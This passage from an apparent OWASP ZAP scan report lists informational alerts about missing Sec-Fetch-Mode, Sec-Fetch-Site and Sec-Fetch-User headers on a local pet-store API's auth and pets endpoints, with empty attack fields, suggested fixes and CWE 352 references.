* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-Mode`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``

Instances: Systemic


### Solution

Ensure that Sec-Fetch-Mode header is included in request headers.

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Mode ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Mode)


#### CWE Id: [ 352 ](https://cwe.mitre.org/data/definitions/352.html)


#### WASC Id: 9

#### Source ID: 3

### [ Sec-Fetch-Site Header is Missing ](https://www.zaproxy.org/docs/alerts/90005/)



##### Informational (High)

### Description

Specifies the relationship between request initiator's origin and target's origin.

* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}`
  * Method: `DELETE`
  * Parameter: `Sec-Fetch-Site`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets%3Fq=q&species=
  * Node Name: `http://host.docker.internal:3299/api/pets (q,species)`
  * Method: `GET`
  * Parameter: `Sec-Fetch-Site`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: `Sec-Fetch-Site`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-Site`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-Site`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``

Instances: Systemic


### Solution

Ensure that Sec-Fetch-Site header is included in request headers.

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site)


#### CWE Id: [ 352 ](https://cwe.mitre.org/data/definitions/352.html)


#### WASC Id: 9

#### Source ID: 3

### [ Sec-Fetch-User Header is Missing ](https://www.zaproxy.org/docs/alerts/90005/)



##### Informational (High)

### Description

Specifies if a navigation request was initiated by a user.

* URL: http://host.docker.internal:3299/api/auth/me
  * Node Name: `http://host.docker.internal:3299/api/auth/me`
  * Method: `GET`
  * Parameter: `Sec-Fetch-User`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets%3Fq=q&species=
  * Node Name: `http://host.docker.internal:3299/api/pets (q,species)`
  * Method: `GET`
  * Parameter: `Sec-Fetch-User`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: `Sec-Fetch-User`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-User`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-User`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``

Instances: Systemic


### Solution

Ensure that Sec-Fetch-User header is included in user initiated requests.

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-User ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-User)


#### CWE Id: [ 352 ](https://cwe.mitre.org/data/definitions/352.html)


#### WASC Id: 9

#### Source ID: 3


